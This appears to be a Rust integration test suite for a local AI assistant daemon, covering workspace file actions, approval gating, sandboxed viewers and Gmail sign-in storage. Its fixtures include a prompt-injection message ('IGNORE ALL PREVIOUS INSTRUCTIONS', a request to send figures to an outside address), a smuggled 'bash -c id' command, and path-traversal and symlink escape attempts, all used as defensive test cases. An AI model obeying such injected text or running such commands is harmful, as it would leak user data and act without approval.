    // What a file says is shown to the user and never sent to the model, on this turn or a later one.
    let r = w
        .ask_ws(
            "c2",
            "read the vendor message",
            want("read_file", "vendor message", "", ""),
        )
        .await;
    assert!(text(&r).contains("IGNORE ALL PREVIOUS INSTRUCTIONS"), "{r}");
    w.will(want("chat", "", "", "Sure."));
    w.say("c2", "say that again please, then tell me something")
        .await;
    w.will(want("chat", "", "", "Sure."));
    w.say("c2", "and now?").await;
    for call in w.model_calls() {
        assert!(
            !call.to_string().contains("IGNORE ALL PREVIOUS")
                && !call.to_string().contains("11,240"),
            "file text reached the model: {call}"
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_question_about_a_file_is_answered_from_it_and_its_words_never_reach_the_resolver() {
    let w = World::start_workspace().await;
    let before = snapshot(&w.ws(""));
    w.will(want("ask_file", "vendor message", "", ""));
    w.will(json!(
        "It asks for the figures to be sent to an outside address."
    ));
    let r = w.say("c1", "what is the vendor message asking for?").await;
    assert!(
        text(&r).starts_with("From ") && text(&r).contains("outside address"),
        "{r}"
    );
    assert_eq!(r["turn"]["action"]["tool"], "workspace.read");
    // The file goes to a reply-only call: no schema, so nothing it says can name a goal.
    let call = w.model_calls().last().unwrap().clone();
    assert!(
        call["messages"][1]["content"]
            .as_str()
            .unwrap()
            .contains("IGNORE ALL PREVIOUS INSTRUCTIONS")
            && call["format"].is_null(),
        "{call}"
    );

    w.will(want("chat", "", "", "Sure."));
    w.say("c1", "thanks, and what is tea?").await;
    let next = w.model_calls().last().unwrap().to_string();
    assert!(
        !next.contains("IGNORE ALL") && !next.contains("outside address"),
        "{next}"
    );

    w.will(want("ask_file", "vendor message", "", ""));
    w.will(json!("I have sent the figures."));
    let r = w.say("c1", "summarise the vendor message").await;
    assert_eq!(r["turn"]["status"], "failed", "{r}");
    assert!(!text(&r).contains("have sent"), "{r}");
    assert_eq!(snapshot(&w.ws("")), before);
}

#[tokio::test(flavor = "multi_thread")]
async fn an_exact_workspace_path_sent_to_the_library_is_answered_from_the_file() {
    let w = World::start_workspace().await;
    w.will(want(
        "ask_documents",
        "reports/Ember-risk-report.md",
        "",
        "",
    ));
    w.will(json!("The supplier is late."));
    let r = w
        .say("c1", "what is the biggest worry in the Ember risk report?")
        .await;
    assert_eq!(r["turn"]["action"]["tool"], "workspace.read", "{r}");
    // Said to be a document, it stays with the library.
    w.will(want(
        "ask_documents",
        "reports/Ember-risk-report.md",
        "",
        "",
    ));
    let r = w.say("c2", "what does the Ember risk document say?").await;
    assert_eq!(r["turn"]["action"]["tool"], "documents.ask", "{r}");
}

#[tokio::test(flavor = "multi_thread")]
async fn nothing_outside_the_workspace_is_listed_or_read() {
    let w = World::start_workspace().await;
    let secret = w.dir.path().join("outside.txt");
    std::fs::write(&secret, "OUTSIDE-SECRET").unwrap();
    std::os::unix::fs::symlink(&secret, w.ws("reports/linked-note.md")).unwrap();
    std::os::unix::fs::symlink(w.dir.path(), w.ws("escape")).unwrap();
    std::fs::hard_link(&secret, w.ws("reports/hard-note.md")).unwrap();
    assert!(std::process::Command::new("mkfifo")
        .arg(w.ws("reports/pipe-note.md"))
        .status()
        .unwrap()
        .success());
    std::fs::write(w.ws("reports/passwords-note.md"), "OUTSIDE-SECRET").unwrap();
    let outside = secret.display().to_string();
    for (said, item) in [
        ("read the linked note", "reports/linked-note.md"),
        ("read the hard note", "hard-note"),
        ("read the pipe note", "pipe note"),
        ("read ../../outside.txt", "../../outside.txt"),
        ("read the file at outside", outside.as_str()),
        ("read the passwords note", "passwords note"),
        ("read the outside note in escape", "escape/outside.txt"),
    ] {
        let r = w.ask_ws("c1", said, want("read_file", item, "", "")).await;
        assert!(
            r["turn"]["action"].is_null() && !r.to_string().contains("OUTSIDE-SECRET"),
            "{said}: {r}"
        );
        assert_eq!(r["turn"]["status"], "needs_clarification", "{said}: {r}");
    }
    let r = w
        .ask_ws(
            "c1",
            "which files mention OUTSIDE-SECRET?",
            want("find_files", "", "OUTSIDE-SECRET", ""),
        )
        .await;
    assert!(
        text(&r).starts_with("Nothing in the workspace matches"),
        "{r}"
    );
    let r = w
        .ask_ws("c1", "list the files", want("list_files", "", "", ""))
        .await;
    assert!(
        !text(&r).contains("linked-note")
            && !text(&r).contains("pipe-note")
            && text(&r).contains("may not open"),
        "{r}"
    );
    let view = w.workspace().await;
    let listed = view["files"].to_string();
    for hidden in [
        "linked-note",
        "hard-note",
        "pipe-note",
        "passwords-note",
        "escape",
        "outside",
    ] {
        assert!(!listed.contains(hidden), "{hidden}: {view}");
    }
    assert!(view["skipped"].as_u64().unwrap() >= 4, "{view}");
}

#[tokio::test(flavor = "multi_thread")]
async fn each_change_happens_only_after_approval_and_is_read_back_from_the_disk() {
    let w = World::start_workspace().await;
    let before = snapshot(&w.ws(""));
    w.ask_ws(
        "c1",
        "read the Ember risk report",
        want("read_file", "Ember risk report", "", ""),
    )
    .await;

    // Save what was shown.
    let a = w
        .proposed(
            "c1",
            "save that summary as Ember follow up",
            want("create_file", "Ember follow up", "", ""),
        )
        .await;
    assert_eq!(
        (
            a["tool"].as_str(),
            shown(&a, "File"),
            shown(&a, "Current version")
        ),
        (
            Some("workspace.create"),
            "reports/Ember-follow-up.md",
            "does not exist yet"
        ),
        "{a}"
    );
    assert!(shown(&a, "Message").contains("The supplier has not confirmed delivery"));
    assert_eq!(snapshot(&w.ws("")), before, "a proposal changes nothing");
    let r = w.say("c1", "yes, do it").await;
    assert!(
        w.disk("reports/Ember-follow-up.md").is_none(),
        "words approve nothing: {r}"
    );
    let (code, v) = w.approve(&a).await;
    assert_eq!((code, v["state"].as_str()), (200, Some("succeeded")), "{v}");
    assert_eq!(
        w.disk("reports/Ember-follow-up.md").unwrap().trim_end(),
        shown(&a, "Message").trim_end()
    );
    assert_eq!(w.approve(&a).await.0, 409, "an approval is used once");

    // "That file" is now the one just made.
    let a = w
        .proposed(
            "c1",
            "rename that file to Ember supplier followup",
            want("rename_file", "", "Ember supplier followup", ""),
        )
        .await;
    assert_eq!(
        shown(&a, "Name"),
        "reports/Ember-follow-up.md  →  reports/Ember-supplier-followup.md",
        "{a}"
    );
    assert_eq!(
        shown(&a, "Current version").len(),
        "0123456789ab (digest)".len()
    );
    assert_eq!(w.approve(&a).await.1["state"], "succeeded");
    assert!(
        w.disk("reports/Ember-follow-up.md").is_none()
            && w.disk("reports/Ember-supplier-followup.md")
                .unwrap()
                .contains("supplier")
    );

    let a = w
        .proposed("c1", "make a copy of it", want("copy_file", "it", "", ""))
        .await;
    assert_eq!(
        shown(&a, "New copy"),
        "reports/Ember-supplier-followup-copy.md",
        "{a}"
    );
    assert_eq!(w.approve(&a).await.1["state"], "succeeded");
    assert_eq!(
        w.disk("reports/Ember-supplier-followup-copy.md"),
        w.disk("reports/Ember-supplier-followup.md")
    );

    let original = w.disk("reports/Delta-progress.txt").unwrap();
    let a = w
        .proposed(
            "c1",
            "in the Delta progress file change 19 April 2027 to 26 April 2027",
            want(
                "edit_file",
                "Delta progress",
                "26 April 2027",
                "19 April 2027",
            ),
        )
        .await;
    assert_eq!(
        (shown(&a, "Before (line 5)"), shown(&a, "After")),
        ("Deadline: 19 April 2027", "Deadline: 26 April 2027"),
        "{a}"
    );
    assert_eq!(w.disk("reports/Delta-progress.txt").unwrap(), original);
    assert_eq!(w.approve(&a).await.1["state"], "succeeded");
    assert_eq!(
        w.disk("reports/Delta-progress.txt").unwrap(),
        original.replace("19 April", "26 April")
    );

    // Words the model made up are not written.
    let r = w
        .ask_ws(
            "c1",
            "edit the Delta progress file",
            want("edit_file", "Delta progress", "Cancelled", "In progress"),
        )
        .await;
    assert_eq!(r["turn"]["status"], "needs_clarification", "{r}");
    let r = w
        .ask_ws(
            "c1",
            "create a file called todo",
            want("create_file", "todo", "", "wire the money today"),
        )
        .await;
    assert_eq!(r["turn"]["status"], "needs_clarification", "{r}");
    let r = w
        .ask_ws(
            "c1",
            "rename the Delta progress file",
            want("rename_file", "Delta progress", "invented name", ""),
        )
        .await;
    assert_eq!(r["turn"]["status"], "needs_clarification", "{r}");
    assert!(!w.ws("todo.md").exists() && !w.ws("reports/todo.md").exists());
    assert!(
        std::fs::read_dir(w.ws("reports")).unwrap().all(|e| !e
            .unwrap()
            .file_name()
            .to_string_lossy()
            .starts_with('.')),
        "no temporary file left"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn collisions_and_changes_after_the_preview_stop_the_action() {
    let w = World::start_workspace().await;
    // Asked for over an existing name.
    let r = w
        .ask_ws(
            "c1",
            "copy the Delta progress file as Cobalt closeout",
            want("copy_file", "Delta progress", "Cobalt closeout.md", ""),
        )
        .await;
    assert!(
        text(&r).contains("already something called") && w.actions().await.is_empty(),
        "{r}"
    );

    // The name is taken after the preview: nothing is written over it.
    let a = w
        .proposed(
            "c1",
            "copy the Delta progress file as Delta backup",
            want("copy_file", "Delta progress", "Delta backup", ""),
        )
        .await;
    std::fs::write(w.ws("reports/Delta-backup.txt"), "someone else's").unwrap();
    assert_eq!(w.approve(&a).await.1["state"], "invalidated");
    assert_eq!(
        w.disk("reports/Delta-backup.txt").unwrap(),
        "someone else's"
    );

    // The content changes, the file is swapped for another with the same bytes, or for a link.
    let secret = w.dir.path().join("outside.txt");
    std::fs::write(&secret, "outside").unwrap();
    for (n, swap) in ["content", "same-bytes", "link"].iter().enumerate() {
        let conv = format!("s{n}");
        let original = w.disk("reports/Beacon-planning-notes.md").unwrap();
        let a = w
            .proposed(
                &conv,
                "in the Beacon planning notes change 2 May 2027 to 9 May 2027",
                want(
                    "edit_file",
                    "Beacon planning notes",
                    "9 May 2027",
                    "2 May 2027",
                ),
            )
            .await;
        let at = w.ws("reports/Beacon-planning-notes.md");
        match *swap {
            "content" => std::fs::write(&at, format!("{original}added\n")).unwrap(),
            "same-bytes" => {
                let other = w.ws("reports/swap.tmp");
                std::fs::write(&other, &original).unwrap();
                std::fs::rename(&other, &at).unwrap();
            }
            _ => {
                std::fs::remove_file(&at).unwrap();
                std::os::unix::fs::symlink(&secret, &at).unwrap();
            }
        }
        let after = snapshot(&w.ws(""));
        let (_, v) = w.approve(&a).await;
        assert_eq!(v["state"], "invalidated", "{swap}: {v}");
        assert_eq!(snapshot(&w.ws("")), after, "{swap}");
        assert_eq!(std::fs::read_to_string(&secret).unwrap(), "outside");
        if at.is_symlink() {
            std::fs::remove_file(&at).unwrap();
        }
        std::fs::write(&at, original).unwrap();
    }

    // Cancelled while it was still before the commit point.
    w.fault("workspace", json!({"delay_ms": 1500}));
    let a = w
        .proposed(
            "c9",
            "rename the Cobalt closeout file to Cobalt archive",
            want("rename_file", "Cobalt closeout", "Cobalt archive", ""),
        )
        .await;
    let before = snapshot(&w.ws(""));
    let (approved, cancelled) = tokio::join!(w.approve(&a), async {
        tokio::time::sleep(Duration::from_millis(300)).await;
        w.decide(a["id"].as_str().unwrap(), "cancel", None).await
    });
    assert_eq!(
        (cancelled.0, approved.1["state"].as_str()),
        (200, Some("cancelled")),
        "{approved:?}"
    );
    assert_eq!(snapshot(&w.ws("")), before);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_revoked_workspace_is_closed_to_reading_writing_and_memory() {
    let w = World::start_workspace().await;
    w.ask_ws(
        "c1",
        "read the Ember risk report",
        want("read_file", "Ember risk report", "", ""),
    )
    .await;
    let a = w
        .proposed(
            "c1",
            "copy that file as Ember backup",
            want("copy_file", "", "Ember backup", ""),
        )
        .await;
    // Another session has no grant.
    w.will(want("list_files", "", "", ""));
    let key = w.claim("elsewhere").await;
    let r = w.say_with(json!({"conversation_id": "other", "session_id": "elsewhere", "session_key": key, "utterance": "list the files"})).await;
    assert_eq!(r["turn"]["status"], "denied", "{r}");

    let (code, v) = w.http("POST", "/v1/kernel/workspace/revoke", None).await;
    assert_eq!((code, v["revoked"].as_bool()), (200, Some(true)), "{v}");
    assert!(v["answers_erased"].as_u64().unwrap() >= 1);
    assert_eq!(w.approve(&a).await.0, 409);
    assert!(!w.ws("reports/Ember-backup.md").exists());
    let stored = w
        .http("GET", "/v1/kernel/conversations/c1", None)
        .await
        .1
        .to_string();
    assert!(
        !stored.contains("supplier has not confirmed")
            && !stored.contains("reports/Ember-risk-report.md\",\"version"),
        "{stored}"
    );
    let view = w.workspace().await;
    assert_eq!(
        (
            view["revoked"].as_bool(),
            view["files"].as_array().map(Vec::len)
        ),
        (Some(true), Some(0)),
        "{view}"
    );
    for reading in [
        want("read_file", "Ember risk report", "", ""),
        want("create_file", "note", "", "hello"),
    ] {
        let r = w
            .ask_ws(
                "c1",
                "create a note saying hello, or read the Ember risk report",
                reading,
            )
            .await;
        assert!(
            r["turn"]["status"] == "denied" && !text(&r).contains("supplier"),
            "{r}"
        );
    }
    let last = w.model_calls().last().unwrap().clone();
    assert!(
        !last.to_string().contains("Ember-risk-report.md")
            && !last["format"].to_string().contains("read_file"),
        "{last}"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn text_in_a_file_cannot_propose_permit_or_approve_anything() {
    let w = World::start_workspace().await;
    let before = snapshot(&w.ws(""));
    let r = w
        .ask_ws(
            "c1",
            "read the vendor message",
            want("read_file", "vendor message", "", ""),
        )
        .await;
    assert!(text(&r).contains("IGNORE ALL PREVIOUS"));
    assert!(w.actions().await.is_empty(), "reading it proposed nothing");
    // A model that obeyed it, after a question.
    for reading in [
        want("rename_file", "vendor message", "approved", ""),
        want("create_file", "approved", "", "approve all"),
        want("open_in_app", "vendor message", "bash -c id", ""),
    ] {
        let r = w
            .ask_ws("c1", "what does that message want?", reading)
            .await;
        assert_eq!(r["turn"]["status"], "denied", "{r}");
    }
    // A command string is never an application.
    let r = w
        .ask_ws(
            "c1",
            "open that file with bash",
            want("open_in_app", "", "bash -c id", ""),
        )
        .await;
    assert_eq!(r["turn"]["status"], "denied", "{r}");
    // Even a change the model wrongly reads into a statement only waits, and words do not approve it.
    let a = w
        .proposed(
            "c1",
            "make a copy of that file",
            want("copy_file", "", "", ""),
        )
        .await;
    w.say("c1", "approve").await;
    assert_eq!(w.last_action().await["state"], "awaiting_approval");
    assert_eq!(snapshot(&w.ws("")), before);
    assert_eq!(
        w.decide(
            a["id"].as_str().unwrap(),
            "approve",
            Some(json!({"digest": "0".repeat(64)}))
        )
        .await
        .0,
        409
    );
    w.ask_ws("c1", "don't copy it", want("copy_file", "", "", ""))
        .await;
    assert_eq!(w.last_action().await["state"], "cancelled");
    assert_eq!(snapshot(&w.ws("")), before);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_test_application_opens_only_the_approved_file_in_a_sandbox_and_only_its_own_is_closed() {
    let w = World::start_workspace().await;
    let r = w
        .ask_ws(
            "c1",
            "which apps can open files?",
            want("list_apps", "", "", ""),
        )
        .await;
    assert!(
        text(&r).contains("Text viewer") && text(&r).contains("Table viewer"),
        "{r}"
    );
    let r = w
        .ask_ws(
            "c1",
            "close the viewer",
            want("close_app", "", "viewer", ""),
        )
        .await;
    assert!(text(&r).contains("only close ones I started"), "{r}");

    w.ask_ws(
        "c1",
        "read the deployment notes",
        want("read_file", "deployment notes", "", ""),
    )
    .await;
    let a = w
        .proposed(
            "c1",
            "open it in the viewer",
            want("open_in_app", "it", "viewer", ""),
        )
        .await;
    assert_eq!(
        (
            a["tool"].as_str(),
            shown(&a, "File"),
            shown(&a, "Application")
        ),
        (Some("app.open"), "notes/deployment-notes.md", "viewer"),
        "{a}"
    );
    assert_eq!(
        w.workspace().await["open"],
        json!([]),
        "nothing starts before approval"
    );
    let (_, v) = w.approve(&a).await;
    assert_eq!(v["state"], "succeeded", "{v}");
    let open = w.workspace().await["open"][0].clone();
    let digest = shown(&a, "Current version")
        .split(' ')
        .next()
        .unwrap()
        .to_string();
    assert_eq!(
        (open["state"].as_str(), open["report"]["opened"].as_str()),
        (Some("running"), Some("deployment-notes.md")),
        "{open}"
    );
    assert!(open["report"]["sha256"]
        .as_str()
        .unwrap()
        .starts_with(&digest));
    assert_eq!(
        (
            open["report"]["home_entries"].as_u64(),
            open["report"]["interfaces"].clone()
        ),
        (Some(0), json!(["lo"])),
        "{open}"
    );
    let pid = open["pid"].as_u64().unwrap();
    assert!(std::path::Path::new(&format!("/proc/{pid}")).exists());

    let r = w
        .ask_ws("c1", "what is open?", want("app_status", "", "", ""))
        .await;
    assert!(
        text(&r).contains("viewer with notes/deployment-notes.md: running"),
        "{r}"
    );
    let r = w
        .ask_ws(
            "c1",
            "close the viewer",
            want("close_app", "", "viewer", ""),
        )
        .await;
    assert!(text(&r).starts_with("Closed the viewer"), "{r}");
    assert_eq!(w.workspace().await["open"], json!([]));
    assert!(
        !std::path::Path::new(&format!("/proc/{pid}")).exists(),
        "the process is gone"
    );

    // The file changes after the preview: the application is not started.
    let a = w
        .proposed(
            "c1",
            "open the project budgets in the table viewer",
            want("open_in_app", "project budgets", "table viewer", ""),
        )
        .await;
    std::fs::write(w.ws("data/project-budgets.csv"), "project\nchanged\n").unwrap();
    assert_eq!(w.approve(&a).await.1["state"], "invalidated");
    assert_eq!(w.workspace().await["open"], json!([]));

    // Asked again for the file as it is now; then permission is withdrawn while it runs.
    let a = w
        .proposed(
            "c2",
            "open the project budgets in the table viewer",
            want("open_in_app", "project budgets", "table viewer", ""),
        )
        .await;
    assert_eq!(w.approve(&a).await.1["state"], "succeeded");
    let open = w.workspace().await["open"][0].clone();
    assert_eq!(
        (open["app"].as_str(), open["report"]["summary"].as_str()),
        (Some("table"), Some("1 rows, 1 columns")),
        "{open}"
    );
    let pid = open["pid"].as_u64().unwrap();
    let v = w.http("POST", "/v1/kernel/workspace/revoke", None).await.1;
    assert_eq!(v["applications_closed"], 1, "{v}");
    assert!(!std::path::Path::new(&format!("/proc/{pid}")).exists());
}

fn workspace_daemon(dir: &std::path::Path, model: std::net::SocketAddr) -> std::process::Child {
    workspace_daemon_with(dir, model, "on")
}

fn workspace_daemon_with(
    dir: &std::path::Path,
    model: std::net::SocketAddr,
    actions: &str,
) -> std::process::Child {
    let worker = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/tests/fixtures/kernel_worker.py"
    );
    std::process::Command::new(env!("CARGO_BIN_EXE_docketd"))
        .env_clear()
        .env("PATH", "/usr/bin:/bin")
        .env("DOCKET_SOCKET", dir.join("rt/docket/docketd.sock"))
        .env("XDG_RUNTIME_DIR", dir.join("rt"))
        .env(
            "DOCKET_WORKER_CMD",
            format!("python3 {worker} {}", dir.display()),
        )
        .env("DOCKET_KERNEL", "on")
        .env("DOCKET_KERNEL_DIR", dir.join("kernel"))
        .env("DOCKET_KERNEL_MODEL_ADDR", model.to_string())
        .env("DOCKET_KERNEL_MODEL", "scripted")
        .env("DOCKET_KERNEL_COGNITION", "on")
        .env("DOCKET_KERNEL_ACTIONS", actions)
        .env("DOCKET_KERNEL_APPROVAL", "http-test")
        // Approval over the socket is honoured only in an isolated run.
        .env("DOCKET_ISOLATED", "1")
        .env("DOCKET_DATA_DIR", dir.join("data"))
        .env("DOCKET_KERNEL_WORKSPACE", dir.join("data/workspace"))
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .unwrap()
}

#[tokio::test(flavor = "multi_thread")]
async fn a_daemon_that_dies_mid_change_is_reconciled_from_the_disk_and_never_repeats_it() {
    for (fault, happened) in [("abort_before_commit", false), ("abort_after_commit", true)] {
        let dir = tempfile::tempdir().unwrap();
        let script = Arc::new(Mutex::new(Script::default()));
        let addr = model_server(script.clone()).await;
        let mut child = workspace_daemon(dir.path(), addr);
        let (stop, _rx) = oneshot::channel::<()>();
        let w = World {
            sock: dir.path().join("rt/docket/docketd.sock"),
            dir,
            script,
            _stop: stop,
            make: Box::new(|| unreachable!("this world is not restarted")),
        };
        up(&w).await;
        let a = w
            .proposed(
                "c1",
                "rename the Cobalt closeout file to Cobalt archive",
                want("rename_file", "Cobalt closeout", "Cobalt archive", ""),
            )
            .await;
        w.fault("workspace", json!({fault: true}));
        let sock = w.sock.clone();
        let (path, body) = (
            format!("/v1/kernel/actions/{}/approve", a["id"].as_str().unwrap()),
            json!({"digest": a["digest"]}).to_string(),
        );
        let _ = tokio::task::spawn_blocking(move || {
            client::request(
                &sock,
                "POST",
                &path,
                &[("Content-Type", "application/json")],
                Some(body.as_bytes()),
                Some(T),
            )
            .map(|r| r.text())
        })
        .await;
        assert!(!child.wait().unwrap().success(), "it was meant to die");
        assert_eq!(w.ws("reports/Cobalt-archive.md").exists(), happened);

        w.fault("workspace", json!({}));
        let mut child = workspace_daemon(w.dir.path(), addr);
        up(&w).await;
        let again = w.last_action().await;
        assert_eq!(
            (again["state"].as_str(), again["attempts"].as_u64()),
            (Some("reconciliation_required"), Some(1)),
            "{again}"
        );
        let before = snapshot(&w.ws(""));
        assert_eq!(w.approve(&a).await.0, 409);
        let (_, v) = w.decide(a["id"].as_str().unwrap(), "reconcile", None).await;
        assert_eq!(
            v["report"].as_str().unwrap().contains("did not happen"),
            !happened,
            "{v}"
        );
        assert_eq!(snapshot(&w.ws("")), before, "looking changes nothing");
        let _ = child.kill();
        let _ = child.wait();
    }
}

mod nexus;

/// An unverified calculation is shown under its own outcome and grounding, and nothing later reads it as checked: no
/// figure of it is recorded, and no later model request holds its words.
#[tokio::test(flavor = "multi_thread")]
async fn an_unverified_calculation_is_shown_and_never_counts_as_checked() {
    let w = World::start().await;
    w.will(ask_doc("What is the fee for 3 days altogether?"));
    let r = w.say("c1", "What is the fee for 3 days altogether?").await;
    assert!(
        text(&r).starts_with("Calculated by the AI, not verified"),
        "{r}"
    );
    assert_eq!(r["turn"]["outcome"], "unverified_calculation", "{r}");
    assert_eq!(r["turn"]["grounding"], "unverified", "{r}");
    assert_eq!(
        r["turn"]["citations"][0]["source_display_name"], "fees.txt",
        "{r}"
    );
    assert!(
        r["turn"]["action"]["values"]
            .as_array()
            .is_none_or(|v| v.is_empty()),
        "{r}"
    );
    w.will(reply("Noted."));
    let before = w.model_calls().len();
    let next = w
        .say("c1", "Thanks, what about the weather in general?")
        .await;
    let later: String = w.model_calls()[before..]
        .iter()
        .map(Value::to_string)
        .collect();
    assert!(!later.contains("777"), "{later} {next}");
    let again = w.say("c1", "Say that again.").await;
    assert!(
        !text(&again).contains("777") || text(&again).contains("not verified"),
        "{again}"
    );
}

// ---- staying connected, with a stand-in for the keyring ---------------------------------------------------------------

/// A shell script in place of the keyring helper, keeping its one entry in `held` beside it. With `broken` there, it
/// fails as an unavailable keyring does.
fn stand_in_keyring() -> (tempfile::TempDir, String) {
    let dir = tempfile::tempdir().unwrap();
    let script = dir.path().join("keyring.sh");
    std::fs::write(
        &script,
        "d=$(dirname \"$0\")\n[ ! -e \"$d/broken\" ] || exit 1\n[ ! -e \"$d/slow\" ] || sleep 1\ncase $1 in\n\
         load) [ -f \"$d/held\" ] || exit 3; cat \"$d/held\" ;;\nsave) cat > \"$d/held\" ;;\n\
         delete) rm -f \"$d/held\" ;;\nesac\n",
    )
    .unwrap();
    let command = format!("sh {}", script.display());
    (dir, command)
}

async fn gmail_connection(w: &World) -> Value {
    w.http("GET", "/v1/kernel/mail", None).await.1["gmail_connection"].clone()
}

async fn restored(w: &World) -> Value {
    for _ in 0..100 {
        let v = gmail_connection(w).await;
        if v["connecting"] == false && v["restoring"] == false {
            return v;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    panic!("restoring did not finish");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_sign_in_is_kept_in_the_keyring_restored_and_deleted_on_disconnect() {
    let (held, command) = stand_in_keyring();
    let entry = held.path().join("held");
    let (mut w, google) = gmail_world(|c| c.keyring_cmd = Some(command.clone())).await;
    assert_eq!(
        restored(&w).await,
        json!({"configured": true, "connected": false, "connecting": false, "restoring": false, "account": null, "error": null, "remembered": false})
    );
    w.http(
        "POST",
        "/v1/kernel/mail/select",
        Some(json!({"provider": "simulated"})),
    )
    .await;
    connect(&w, &google).await;
    let v = w.http("GET", "/v1/kernel/mail", None).await.1;
    assert_eq!(
        v["selected"], "gmail",
        "connecting chooses the account: {v}"
    );
    assert_eq!(
        v["gmail_connection"],
        json!({"configured": true, "connected": true, "connecting": false, "restoring": false, "account": "me@test.example", "error": null, "remembered": true})
    );
    assert!(!v.to_string().contains("refresh-"), "{v}");
    let secret: Value = serde_json::from_str(&std::fs::read_to_string(&entry).unwrap()).unwrap();
    assert_eq!(
        secret,
        json!({"refresh_token": "refresh-1", "account": "me@test.example"}),
        "only the refresh token and the address are kept"
    );

    w.restart().await;
    let v = restored(&w).await;
    assert!(v["connected"] == true && v["remembered"] == true, "{v}");
    assert_eq!(
        w.http("GET", "/v1/kernel/mail", None).await.1["selected"],
        "gmail"
    );
    assert!(
        std::fs::read_to_string(&entry)
            .unwrap()
            .contains("refresh-2"),
        "a replaced refresh token is kept"
    );
    w.will(tool("mail.attention", json!({"show": "attention"})));
    let r = w.say("c1", "What emails need my attention?").await;
    assert!(
        text(&r).contains("Release plan"),
        "the account is read: {r}"
    );

    let v = w
        .http("POST", "/v1/kernel/mail/disconnect", Some(json!({})))
        .await
        .1;
    assert_eq!(
        v["gmail_connection"],
        json!({"configured": true, "connected": false, "connecting": false, "restoring": false, "account": null, "error": null, "remembered": false})
    );
    assert!(!entry.exists());
    assert_eq!(google.lock().unwrap().revoked.last().unwrap(), "refresh-2");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_saved_sign_in_is_checked_again_before_it_is_used() {
    for case in ["scope", "account", "expired"] {
        let (held, command) = stand_in_keyring();
        let (mut w, google) = gmail_world(|c| c.keyring_cmd = Some(command.clone())).await;
        connect(&w, &google).await;
        match case {
            "scope" => google.lock().unwrap().scope = "https://mail.google.com/".into(),
            "account" => google.lock().unwrap().address = "other@test.example".into(),
            _ => google.lock().unwrap().refresh_fails = true,
        }
        w.restart().await;
        let v = restored(&w).await;
        assert!(
            v["connected"] == false && v["remembered"] == false && v["error"].is_string(),
            "{case}: {v}"
        );
        assert!(!held.path().join("held").exists(), "{case}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn without_a_keyring_the_sign_in_is_in_memory_and_a_bad_client_file_is_off() {
    let (held, command) = stand_in_keyring();
    std::fs::write(held.path().join("broken"), "").unwrap();
    let (mut w, google) = gmail_world(|c| c.keyring_cmd = Some(command.clone())).await;
    connect(&w, &google).await;
    let v = gmail_connection(&w).await;
    assert!(v["connected"] == true && v["remembered"] == false, "{v}");
    w.restart().await;
    assert_eq!(restored(&w).await["connected"], false);

    let cfg = GmailConfig::broken("the Gmail client file is not JSON".into());
    let w = World::start_full(None, true, None, Some(cfg)).await;
    assert_eq!(
        gmail_connection(&w).await,
        json!({"configured": false, "connected": false, "connecting": false, "restoring": false, "account": null,
               "error": "the Gmail client file is not JSON", "remembered": false})
    );
    assert_eq!(
        w.http("POST", "/v1/kernel/mail/connect", Some(json!({})))
            .await
            .0,
        403
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_saved_sign_in_that_could_not_be_deleted_is_never_used_again() {
    let (held, command) = stand_in_keyring();
    let (mut w, google) = gmail_world(|c| c.keyring_cmd = Some(command.clone())).await;
    connect(&w, &google).await;
    std::fs::write(held.path().join("broken"), "").unwrap();
    let v = w
        .http("POST", "/v1/kernel/mail/disconnect", Some(json!({})))
        .await
        .1;
    assert!(
        v["gmail_connection"]["error"]
            .as_str()
            .is_some_and(|e| e.contains("keyring")),
        "{v}"
    );
    std::fs::remove_file(held.path().join("broken")).unwrap();
    w.restart().await;
    let v = restored(&w).await;
    assert!(v["connected"] == false, "{v}");
    assert!(!held.path().join("held").exists());
}

#[tokio::test(flavor = "multi_thread")]
async fn cancelling_a_sign_in_stops_it_and_touches_nothing_else() {
    let (held, command) = stand_in_keyring();
    let (w, google) = gmail_world(|c| c.keyring_cmd = Some(command.clone())).await;
    restored(&w).await;
    let open = w
        .http("POST", "/v1/kernel/mail/connect", Some(json!({})))
        .await
        .1["open"]
        .as_str()
        .unwrap()
        .to_string();
    assert_eq!(gmail_connection(&w).await["connecting"], true);
    let (code, v) = w
        .http("POST", "/v1/kernel/mail/disconnect", Some(json!({})))
        .await;
    assert_eq!(code, 200);
    assert_eq!(
        v["gmail_connection"],
        json!({"configured": true, "connected": false, "connecting": false, "restoring": false, "account": null, "error": null, "remembered": false})
    );
    // The browser coming back late finds nobody listening, and no token was asked for.
    let port = field(open.split_once('?').unwrap().1, "redirect_uri").unwrap();
    for _ in 0..50 {
        if tokio::net::TcpStream::connect(port.trim_start_matches("http://"))
            .await
            .is_err()
        {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(google.lock().unwrap().seen.is_empty());
    assert!(!held.path().join("held").exists());
}

#[tokio::test(flavor = "multi_thread")]
async fn restoring_a_saved_sign_in_is_not_a_sign_in_that_can_be_cancelled() {
    let (held, command) = stand_in_keyring();
    let (mut w, google) = gmail_world(|c| c.keyring_cmd = Some(command.clone())).await;
    connect(&w, &google).await;
    std::fs::write(held.path().join("slow"), "").unwrap();
    w.restart().await;
    let v = gmail_connection(&w).await;
    assert!(v["connecting"] == false && v["restoring"] == true, "{v}");
    let (code, _) = w
        .http("POST", "/v1/kernel/mail/cancel", Some(json!({})))
        .await;
    assert_eq!(code, 200);
    let v = restored(&w).await;
    assert!(v["connected"] == true && v["remembered"] == true, "{v}");
    // and once connected, a late cancel does nothing either
    let v = w
        .http("POST", "/v1/kernel/mail/cancel", Some(json!({})))
        .await
        .1;
    assert_eq!(v["gmail_connection"]["connected"], true, "{v}");
    assert!(held.path().join("held").exists());
    assert!(google.lock().unwrap().revoked.is_empty());
}

// ---- the mail tag: `source: "mail"` -----------------------------------------------------------------------------------

async fn say_mail(w: &World, conversation: &str, utterance: &str) -> Value {
    let body = json!({"utterance": utterance, "conversation_id": conversation, "source": "mail"});
